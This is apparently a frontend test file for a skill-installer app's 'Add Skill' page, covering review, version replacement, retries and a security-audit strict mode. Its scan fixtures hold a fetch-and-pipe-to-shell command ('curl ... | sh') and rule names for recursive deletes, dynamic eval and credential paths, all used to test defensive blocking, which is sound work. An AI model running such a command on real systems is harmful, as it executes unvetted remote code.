// @vitest-environment jsdom
import { act, fireEvent, screen, waitFor } from '@testing-library/react';
import { MemoryRouter } from 'react-router-dom';
import { beforeEach, describe, expect, it, vi } from 'vitest';
import { AddSkill } from '../../../src/renderer/src/pages/AddSkill';
import {
  notifyConfigChanged,
  onOpenSettingsRequest,
} from '../../../src/renderer/src/settings-events';
import { renderWithI18n } from './render';

const contentClean = {
  level: 'docs' as const,
  capabilities: {
    scripts: 0,
    hooks: 0,
    network: false,
    subprocess: false,
    env: false,
    writes: false,
    credentialPaths: false,
  },
  findings: [],
  summary: { review: 0, notice: 0, info: 0 },
  scannedAt: 'x',
  scannerVersion: 1,
};

const reviewAudit = {
  level: 'scripts' as const,
  capabilities: {
    scripts: 1,
    hooks: 0,
    network: true,
    subprocess: false,
    env: false,
    writes: false,
    credentialPaths: false,
  },
  findings: [
    {
      ruleId: 'exec-pipe-shell',
      category: 'execution' as const,
      attention: 'review' as const,
      confidence: 'high' as const,
      file: 'scripts/install.sh',
      line: 1,
      snippet: 'curl https://example.test/a | sh',
      scope: 'script' as const,
    },
  ],
  summary: { review: 1, notice: 0, info: 0 },
  scannedAt: 'x',
  scannerVersion: 1,
};

function target(id: string, name: string, writable = true) {
  return {
    id,
    name,
    skillsDir: `/h/${id}/skills`,
    exists: true,
    writable,
    skillCount: 0,
  };
}

function installed(overrides: Record<string, unknown> = {}) {
  return {
    name: 'demo',
    sourcePath: 'C:/skills/demo',
    source: { kind: 'local', path: 'C:/skills/demo' },
    hash: 'abc',
    targets: ['claude'],
    installedAt: '2026-12-01T00:00:00.000Z',
    status: 'ok',
    ...overrides,
  };
}

function mockApi(overrides: Record<string, unknown> = {}) {
  window.skillpack = {
    pickFolder: vi.fn().mockResolvedValue('C:/skills/demo'),
    inspect: vi.fn().mockResolvedValue({
      path: 'C:/skills/demo',
      name: 'demo',
      description: 'demo skill',
      hash: 'abc',
    }),
    audit: vi.fn().mockResolvedValue(contentClean),
    detect: vi
      .fn()
      .mockResolvedValue([
        target('claude', 'Claude Code'),
        target('codex', 'Codex'),
      ]),
    list: vi.fn().mockResolvedValue([]),
    getConfig: vi.fn().mockResolvedValue({ content: { failOn: 'none' } }),
    add: vi
      .fn()
      .mockResolvedValue([
        { targetId: 'claude', ok: true, action: 'installed', message: 'ok' },
      ]),
    ...overrides,
  } as never;
}

function renderAddSkill() {
  return renderWithI18n(
    <MemoryRouter>
      <AddSkill />
    </MemoryRouter>,
    'en',
  );
}

async function openReview() {
  fireEvent.click(await screen.findByRole('button', { name: 'Choose folder' }));
  await screen.findByRole('heading', { name: 'Review' });
}

describe('AddSkill', () => {
  beforeEach(() => {
    localStorage.clear();
  });

  it('previews a folder in the review step', async () => {
    mockApi();
    renderAddSkill();
    await openReview();
    expect(screen.getByText('demo skill')).toBeInTheDocument();
    expect(screen.getByText('C:/skills/demo')).toBeInTheDocument();
  });

  it('disables targets that already hold the same version', async () => {
    const add = vi.fn().mockResolvedValue([]);
    mockApi({ list: vi.fn().mockResolvedValue([installed()]), add });
    renderAddSkill();
    await openReview();

    expect(screen.getByLabelText('Claude Code')).toBeDisabled();
    expect(screen.getByLabelText('Codex')).toBeChecked();
    fireEvent.click(screen.getByRole('button', { name: 'Install' }));

    await waitFor(() => expect(add).toHaveBeenCalledTimes(1));
    const payload = (add as ReturnType<typeof vi.fn>).mock.calls[0][0] as {
      targetIds: string[];
      force?: boolean;
    };
    expect(payload.targetIds).toEqual(['codex']);
    expect(payload.force).toBeUndefined();
  });

  it('requires the replacement checkbox for a different version', async () => {
    const add = vi.fn().mockResolvedValue([]);
    mockApi({
      list: vi.fn().mockResolvedValue([installed({ hash: 'old' })]),
      add,
    });
    renderAddSkill();
    await openReview();

    expect(
      screen.getByText('A different version is installed'),
    ).toBeInTheDocument();
    const claude = screen.getByLabelText('Claude Code') as HTMLInputElement;
    expect(claude).toBeDisabled();
    expect(claude.checked).toBe(true);
    const codex = screen.getByLabelText('Codex') as HTMLInputElement;
    expect(codex.checked).toBe(false);
    expect(screen.getByRole('button', { name: 'Install' })).toBeDisabled();
    fireEvent.click(screen.getByLabelText('Replace existing version'));
    expect(claude).toBeDisabled();
    expect(claude.checked).toBe(true);
    fireEvent.click(screen.getByRole('button', { name: 'Install' }));

    await waitFor(() => expect(add).toHaveBeenCalledTimes(1));
    const payload = (add as ReturnType<typeof vi.fn>).mock.calls[0][0] as {
      targetIds: string[];
      force?: boolean;
    };
    expect(payload.targetIds).toContain('claude');
    expect(payload.force).toBe(true);
  });

  it('allows adding a new target while replacing an installed version', async () => {
    const add = vi.fn().mockResolvedValue([]);
    mockApi({
      list: vi.fn().mockResolvedValue([installed({ hash: 'old' })]),
      add,
    });
    renderAddSkill();
    await openReview();
    fireEvent.click(screen.getByLabelText('Replace existing version'));
    fireEvent.click(screen.getByLabelText('Codex'));
    fireEvent.click(screen.getByRole('button', { name: 'Install' }));
    await waitFor(() => expect(add).toHaveBeenCalledTimes(1));
    const payload = (add as ReturnType<typeof vi.fn>).mock.calls[0][0] as {
      targetIds: string[];
    };
    expect(payload.targetIds.sort()).toEqual(['claude', 'codex']);
  });

  it('keeps a same-name skill from another folder separate instead of replacing', async () => {
    const add = vi.fn().mockResolvedValue([]);
    mockApi({
      list: vi.fn().mockResolvedValue([
        installed({
          hash: 'old',
          sourcePath: '/other/demo',
          source: { kind: 'local', path: '/other/demo' },
        }),
      ]),
      add,
    });
    renderAddSkill();
    await openReview();

    expect(
      screen.getByText(/already installed from another folder/),
    ).toBeInTheDocument();
    expect(
      screen.queryByLabelText('Replace existing version'),
    ).not.toBeInTheDocument();
    expect(screen.getByLabelText('Claude Code')).toBeEnabled();
  });

  it('blocks install in strict mode when a review item exists', async () => {
    mockApi({
      getConfig: vi.fn().mockResolvedValue({ content: { failOn: 'review' } }),
      audit: vi.fn().mockResolvedValue({
        level: 'scripts',
        capabilities: {
          scripts: 1,
          hooks: 0,
          network: true,
          subprocess: false,
          env: false,
          writes: false,
          credentialPaths: false,
        },
        findings: [
          {
            ruleId: 'exec-pipe-shell',
            category: 'execution',
            attention: 'review',
            confidence: 'high',
            file: 'scripts/install.sh',
            line: 1,
            snippet: 'curl https://example.test/a | sh',
            scope: 'script',
          },
        ],
        summary: { review: 1, notice: 0, info: 0 },
        scannedAt: 'x',
        scannerVersion: 1,
      }),
    });
    renderAddSkill();
    await openReview();

    expect(
      screen.getByText('Strict mode blocked the installation.'),
    ).toBeInTheDocument();
    expect(screen.getByRole('button', { name: 'Install' })).toBeDisabled();
    expect(
      screen.getByText('Downloads and runs through a shell'),
    ).toBeInTheDocument();
  });

  it('points to Agents when no target is writable', async () => {
    mockApi({
      detect: vi
        .fn()
        .mockResolvedValue([target('claude', 'Claude Code', false)]),
    });
    renderAddSkill();
    await openReview();

    expect(screen.getByText(/No writable Agent directory/)).toBeInTheDocument();
    expect(
      screen.getByRole('link', { name: 'Configure Agents' }),
    ).toHaveAttribute('href', '/agents');
    expect(screen.getByRole('button', { name: 'Install' })).toBeDisabled();
  });

  it('retries only the failed targets', async () => {
    const add = vi
      .fn()
      .mockResolvedValueOnce([
        { targetId: 'claude', ok: false, action: 'failed', message: 'boom' },
      ])
      .mockResolvedValueOnce([
        { targetId: 'claude', ok: true, action: 'installed', message: 'ok' },
      ]);
    mockApi({ add });
    renderAddSkill();
    await openReview();
    fireEvent.click(screen.getByRole('button', { name: 'Install' }));

    await screen.findByRole('heading', { name: 'Results' });
    expect(screen.getByText(/boom/)).toBeInTheDocument();
    fireEvent.click(screen.getByRole('button', { name: 'Retry failed' }));

    await waitFor(() => expect(add).toHaveBeenCalledTimes(2));
    const retry = (add as ReturnType<typeof vi.fn>).mock.calls[1][0] as {
      targetIds: string[];
    };
    expect(retry.targetIds).toEqual(['claude']);
  });

  it('goes back to the folder step', async () => {
    mockApi();
    renderAddSkill();
    await openReview();
    fireEvent.click(screen.getByRole('button', { name: 'Back' }));
    expect(
      await screen.findByRole('button', { name: 'Choose folder' }),
    ).toBeInTheDocument();
  });

  it('reuses a recent folder', async () => {
    localStorage.setItem(
      'skillpack.recentSkillFolders',
      JSON.stringify(['C:/skills/demo']),
    );
    mockApi();
    renderAddSkill();
    fireEvent.click(
      await screen.findByRole('button', { name: 'C:/skills/demo' }),
    );
    expect(await screen.findByText('demo skill')).toBeInTheDocument();
  });

  it('expands all check findings', async () => {
    const ruleIds = [
      'exec-pipe-shell',
      'recursive-delete',
      'dynamic-exec',
      'dynamic-eval',
      'secret-material',
      'credential-path',
    ];
    const findings = ruleIds.map((ruleId, index) => ({
      ruleId,
      category: 'execution' as const,
      attention: 'notice' as const,
      confidence: 'medium' as const,
      file: 'scripts/a.sh',
      line: index + 1,
      snippet: 'x',
      scope: 'script' as const,
    }));
    mockApi({
      audit: vi.fn().mockResolvedValue({
        level: 'scripts',
        capabilities: {
          scripts: 1,
          hooks: 0,
          network: false,
          subprocess: false,
          env: false,
          writes: false,
          credentialPaths: false,
        },
        findings,
        summary: { review: 0, notice: 6, info: 0 },
        scannedAt: 'x',
        scannerVersion: 1,
      }),
    });
    renderAddSkill();
    await openReview();
    const last = 'References common key/config paths';
    expect(screen.queryByText(last)).not.toBeInTheDocument();
    fireEvent.click(
      screen.getByRole('button', { name: 'Show all 6 findings' }),
    );
    expect(screen.getByText(last)).toBeInTheDocument();
  });

  it('reports skipped targets in the result summary', async () => {
    mockApi({
      add: vi.fn().mockResolvedValue([
        {
          targetId: 'claude',
          ok: true,
          action: 'skipped',
          message: 'destination exists',
        },
      ]),
    });
    renderAddSkill();
    await openReview();
    fireEvent.click(screen.getByRole('button', { name: 'Install' }));
    expect(
      await screen.findByText('0 installed · 1 skipped · 0 failed'),
    ).toBeInTheDocument();
  });

  it('reminds users to refresh open sessions after installing', async () => {
    mockApi({
      add: vi.fn().mockResolvedValue([
        { targetId: 'claude', ok: true, action: 'installed', message: 'ok' },
        { targetId: 'codex', ok: true, action: 'installed', message: 'ok' },
      ]),
    });
    renderAddSkill();
    await openReview();
    fireEvent.click(screen.getByRole('button', { name: 'Install' }));
    expect(
      await screen.findByText('Open sessions may need a refresh'),
    ).toBeInTheDocument();
    expect(screen.getByText(/Claude Code, Codex/)).toBeInTheDocument();
    expect(screen.getByText(/\/reload-skills/)).toBeInTheDocument();
  });

  it('keeps review state when opening settings and unblocks after policy change', async () => {
    const getConfig = vi
      .fn()
      .mockResolvedValueOnce({ content: { failOn: 'review' } })
      .mockResolvedValue({ content: { failOn: 'none' } });
    mockApi({ getConfig, audit: vi.fn().mockResolvedValue(reviewAudit) });
    const opened = vi.fn();
    const off = onOpenSettingsRequest(opened);
    renderAddSkill();
    await openReview();
    expect(
      screen.getByText('Strict mode blocked the installation.'),
    ).toBeInTheDocument();

    fireEvent.click(screen.getByRole('button', { name: 'Open settings' }));
    expect(opened).toHaveBeenCalledTimes(1);
    expect(screen.getByRole('heading', { name: 'Review' })).toBeInTheDocument();

    act(() => notifyConfigChanged());
    expect(
      await screen.findByLabelText('I understand and still want to install'),
    ).toBeInTheDocument();
    fireEvent.click(
      screen.getByLabelText('I understand and still want to install'),
    );
    expect(screen.getByRole('button', { name: 'Install' })).not.toBeDisabled();
    off();
  });
});
